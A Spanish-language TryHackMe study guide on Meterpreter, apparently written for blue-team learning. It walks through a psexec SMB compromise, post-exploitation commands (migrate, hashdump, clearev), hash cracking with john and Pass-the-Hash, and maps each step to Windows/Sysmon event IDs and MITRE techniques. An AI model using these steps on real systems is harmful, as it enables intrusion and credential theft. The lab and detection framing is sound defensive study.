# TryHackMe — Metasploit: Meterpreter

**Fecha:** 9 de diciembre de 2026 · **Ruta:** Cyber Security 101 → Metasploit: Meterpreter
**Propósito:** entender Meterpreter como payload de post-explotación (in-memory, migración entre procesos, volcado de credenciales y búsqueda de archivos) a partir de un compromiso por SMB con `psexec`, y traducir cada acción a lo que deja huella para el lado defensivo.

> Enfoque de aprendizaje y detección (Blue Team). Sin flags, contraseñas ni hashes de la sala; ejemplos genéricos. Continúa la guía de [Metasploit (Introduction + Exploitation)](metasploit-guia-soc.md).

## 1. Diccionario de siglas

| Sigla | Significado |
|---|---|
| C2 | Command and Control (mando y control) |
| RAM | Random Access Memory (memoria volátil) |
| TLS | Transport Layer Security (cifrado de transporte) |
| IDS / IPS | Intrusion Detection / Prevention System |
| SMB | Server Message Block (compartición de archivos, puerto 445) |
| SAM | Security Account Manager (base de cuentas locales de Windows) |
| NTLM / LM | formatos de hash de autenticación de Windows (NT / LAN Manager) |
| RID | Relative Identifier (número de cuenta dentro del dominio/equipo) |
| DLL | Dynamic-Link Library (librería enlazada en tiempo de ejecución) |
| PtH | Pass-the-Hash (autenticarse presentando el hash) |
| EID | Event ID (identificador de evento de Windows/Sysmon) |

## 2. Qué es Meterpreter

Meterpreter es un **payload** de Metasploit que actúa como **agente** dentro de una arquitectura **C2**: queda corriendo en la víctima y recibe órdenes del atacante. Tres rasgos lo hacen sigiloso:

1. **In-memory / fileless (en memoria / sin archivo):** corre en la RAM y no escribe un `meterpreter.exe` en disco. El AV tradicional, que escanea archivos nuevos en disco, no tiene qué cazar.
2. **Process injection (inyección en proceso):** se esconde dentro de un proceso legítimo ya en ejecución, así que en la lista de procesos no aparece ningún "meterpreter". Usa **Reflective DLL Injection** (carga su DLL directo en memoria, sin el cargador normal de Windows); por eso tampoco aparece un `meterpreter.dll` en los módulos del proceso.
3. **TLS:** cifra el canal con el atacante. Si la organización no inspecciona tráfico cifrado, el IDS/IPS no ve los comandos.

> Realidad: los AV modernos **sí** lo detectan por comportamiento. El sigilo es parcial. Y aunque el tráfico vaya cifrado, quedan señales: *beaconing* (conexiones periódicas al C2), certificado autofirmado por defecto y huella JA3 del cliente TLS.

## 3. Flavors: staged vs stageless

- **Staged (por etapas):** llega un *stager* chico que se conecta y **descarga el resto** (el *stage*). Payload inicial más pequeño.
- **Stageless / inline / single:** todo viaja de una vez, en un paquete más grande.

Se distinguen por **un solo carácter** en el nombre:

| Nombre | Tipo |
|---|---|
| `windows/x64/meterpreter/reverse_tcp` (slash `/`) | **staged** |
| `windows/x64/meterpreter_reverse_tcp` (guion bajo `_`) | **stageless** |

Lectura del nombre completo: `<SO>/<arquitectura>/meterpreter<tipo>/<conexión>`.
Tipos de conexión: **reverse** (la víctima se conecta hacia el atacante, saliente), **bind** (la víctima abre un puerto y espera), **http/https** (disfrazado de web).

Listar los disponibles: `msfvenom --list payloads | grep meterpreter`.

**Lectura SOC:** un **staged** se delata por una conexión chica seguida de una **descarga grande inmediata** (el stage). Un **bind** deja un **puerto nuevo escuchando** en un equipo de usuario. Un **reverse** se corta con *egress filtering* (filtrado de salida).

## 4. Comandos de Meterpreter

Siempre `help` primero: cada versión trae comandos distintos, y tras un `load` el menú cambia. Agrupados por objetivo:

| Objetivo | Comandos |
|---|---|
| Reconocimiento | `sysinfo`, `getuid`, `getpid`, `ps`, `ifconfig`, `netstat`, `arp` |
| Archivos | `cd`, `ls`, `pwd`, `cat`, `search`, `upload`, `download`, `rm` |
| Escalar privilegios | `getsystem` |
| Credenciales | `hashdump`, `keyscan_start/stop/dump` |
| Evasión / persistencia | `migrate`, `clearev`, `timestomp` |
| Pivoteo | `portfwd`, `route` |

Con `load` se cargan extensiones: `load python` (intérprete de Python en la víctima sin que esté instalado), `load kiwi` (mimikatz: `creds_all`, `lsa_dump_sam`, `dcsync`, `golden_ticket_create`, `wifi_list`).

> `getuid` = "¿quién soy YO?" (contexto de ejecución). `net user` (comando de Windows) = "¿qué cuentas EXISTEN?". No confundir.

## 5. Post-explotación: el flujo práctico

Compromiso por SMB con `psexec` y post-explotación completa:

```
use exploit/windows/smb/psexec
set RHOSTS <IP_VICTIMA>
set SMBUser <usuario>
set SMBPass <password>
set LHOST <IP_ATACANTE>
show options            # verificar antes de disparar
exploit                 # repetir si "no session": suele ser timing
```

Dentro de la sesión:

```
sysinfo                 # computer name, dominio, OS, arquitectura
getuid                  # ¿SYSTEM?
ps                      # procesos (columna Arch y User)
migrate <PID>           # mudarse a un proceso x64 + SYSTEM (ver sección 6)
hashdump                # volcar la SAM
search -f <nombre>      # buscar un archivo por nombre (es search, NO find)
cat "<ruta>"            # leer contenido (comillas si la ruta tiene espacios)
```

**Lectura de un hashdump** (`usuario:RID:hashLM:hashNT:::`):

| Campo | Ejemplo | Significado |
|---|---|---|
| RID | `500` / `501` / `1000+` | 500 = Administrator integrado, 501 = Guest, 1000+ = cuentas creadas |
| LM (3º) | `aad3b435b51404ee...` | LM deshabilitado (normal); aparece duplicado |
| NT (4º) | `31d6cfe0d16ae931...` | el NTLM que importa; `31d6...` = **contraseña vacía** |

> Método anti-error: leer campo por campo. El NTLM que se reporta es el **4º campo**, nunca el `aad3` ni el RID.

**Crackeo:** un hash no se desencripta, se crackea (probar candidatos y comparar). Online (base precalculada tipo CrackStation) u offline (`john --format=nt hash.txt --wordlist=rockyou.txt`). Si cae al instante, la contraseña estaba en diccionario → **contraseña débil**, aunque "parezca" fuerte.
**Pass-the-Hash:** con NTLM el hash *es* la credencial; se presenta sin crackear. Se ve como Security EID 4624, Logon Type 3, paquete NTLM, desde un origen inusual (MITRE T1550.002).

## 6. Errores reales y cómo se resuelven

La parte más útil: esto no sale en el tutorial, pero sí en la práctica.

- **`hashdump` → "Operation failed: Incorrect function".** Desajuste de arquitectura: Meterpreter x86 (32 bits) sobre Windows x64. Diagnóstico: `getuid` confirma `SYSTEM` (no es privilegios) y `sysinfo` muestra `Meterpreter: x86/windows`. Solución: `ps` → elegir un proceso **x64 + SYSTEM** (p. ej. un `svchost.exe` de SYSTEM; evitar `lsass.exe` por ruidoso y `TrustedInstaller.exe` porque se apaga solo) → `migrate <PID>` → reintentar `hashdump`.
- **`Send timed out` vs `unreachable`.** `timed out` = sesión **lenta pero viva** → reintentar o `sessions -i <id> --timeout 90`. `unreachable (Rex::ConnectionTimeout)` = **no hay nadie del otro lado** (víctima caída / puerto cerrado) → verificar con `nmap -p445 <IP>`.
- **`Exploit completed, but no session was created`.** La explotación entró (autenticó y ejecutó), pero la sesión reverse no volvió. Causa típica: **timing** (también AV o firewall de salida). Primera movida: **reintentar** 2-3 veces.
- **Al reiniciar la máquina de lab cambian las IP.** Leer la IP del panel (nunca inventarla) y re-setear `RHOSTS`/`LHOST`. Una `msfconsole` nueva **borra los `set`** anteriores.
- **`cat` falla con rutas con espacios.** Envolver la ruta en **comillas**: `cat "C:\Program Files (x86)\...\archivo.txt"`.

## 7. Lectura SOC — qué deja huella

| Acción del atacante | Detección (Sysmon / Windows) | MITRE ATT&CK |
|---|---|---|
| Acceso por `psexec` (SMB) | Servicio nuevo **EID 7045/4697** + logon **NTLM Type 3 (EID 4624)** | T1021.002 |
| PowerShell ejecutando el payload | **EID 4104** (Script Block) / **EID 4688** | T1059.001 |
| `migrate` a otro proceso | Sysmon **EID 8** (CreateRemoteThread) + **EID 10** (ProcessAccess) | T1055 |
| `hashdump` (acceso a SAM/LSASS) | Sysmon **EID 10** → TargetImage `lsass.exe` | T1003.001 |
| `clearev` (borrado de logs) | Security **EID 1102** + System **EID 104** | T1070.001 |
| `shell` / svchost con padre anómalo | Sysmon **EID 1** (padre normal de svchost = `services.exe`) | T1055 |

> Idea para fijar: "proceso legítimo + comportamiento ilegítimo = alerta". El SOC no mira el nombre del proceso, mira lo que hace. Y "un atacante que borra logs no borra la evidencia: crea evidencia nueva" — por eso se centralizan en el SIEM (Wazuh): un log que ya salió del equipo no se borra desde ahí.

## 8. Cómo pensar cuando algo falla

- **Lee el error: casi siempre trae la solución.** "Incorrect function" + SYSTEM → arquitectura, migra a x64. "Send timed out ... --timeout" → la propia línea da el arreglo. "cannot find the file specified" con espacios → comillas.
- **Diagnostica antes de forzar.** Ante `hashdump` fallido: ¿tengo privilegios (`getuid`)? ¿calza la arquitectura (`sysinfo`)? Dos preguntas que resuelven el 90% de los casos.
- **`timed out` ≠ `unreachable`.** Lento pero vivo vs muerto. Se arreglan distinto.
- **Revisa todas las pistas antes de cerrar.** En triage, quedarse con la primera hipótesis es dejar pasar el incidente real.
- **Cuestiona el estado viejo.** La IP del lab cambia al reiniciar; una consola nueva pierde los `set`; una sesión puede estar muerta.

## 9. Preguntas de repaso

1. ¿Por qué un AV tradicional tiene problemas para detectar Meterpreter?
2. ¿Qué diferencia a `meterpreter/reverse_tcp` de `meterpreter_reverse_tcp`?
3. En un hashdump, ¿cómo sabes que una cuenta no tiene contraseña?
4. `hashdump` falla con "Incorrect function" pero `getuid` dice SYSTEM. ¿Causa y solución?
5. Diferencia entre "Send timed out" y "unreachable".
6. ¿Qué comando pone una sesión en segundo plano sin cerrarla?
7. SOC: servicio nuevo con nombre aleatorio (EID 7045) + logon NTLM Type 3. ¿Qué técnica y qué MITRE?
8. ¿Qué diferencia hay entre `show options` y `show payloads`?

<details>
<summary><strong>Respuestas</strong></summary>

1. Corre en memoria (RAM) y no escribe archivo en disco (*fileless*); el AV tradicional escanea archivos en disco. Los modernos igual lo cazan por comportamiento.
2. El slash `/` = **staged** (stager chico + descarga del stage); el guion bajo `_` = **stageless** (todo de una vez).
3. El 4º campo (NT) es `31d6cfe0d16ae931b73c59d7e0c089c0`, el hash NT de contraseña vacía. El `aad3...` es solo LM deshabilitado, no un hallazgo.
4. Arquitectura: Meterpreter x86 sobre SO x64. Solución: migrar a un proceso x64 + SYSTEM y reintentar.
5. `timed out` = sesión lenta pero viva (reintentar / subir timeout); `unreachable` = no hay nadie del otro lado (víctima caída, puerto cerrado, red).
6. `background` (o CTRL+Z).
7. Ejecución remota por SMB tipo **psexec** (crea un servicio y se autentica por SMB). MITRE **T1021.002**.
8. `show options` = parámetros a configurar del módulo; `show payloads` = payloads compatibles con el módulo cargado.

</details>
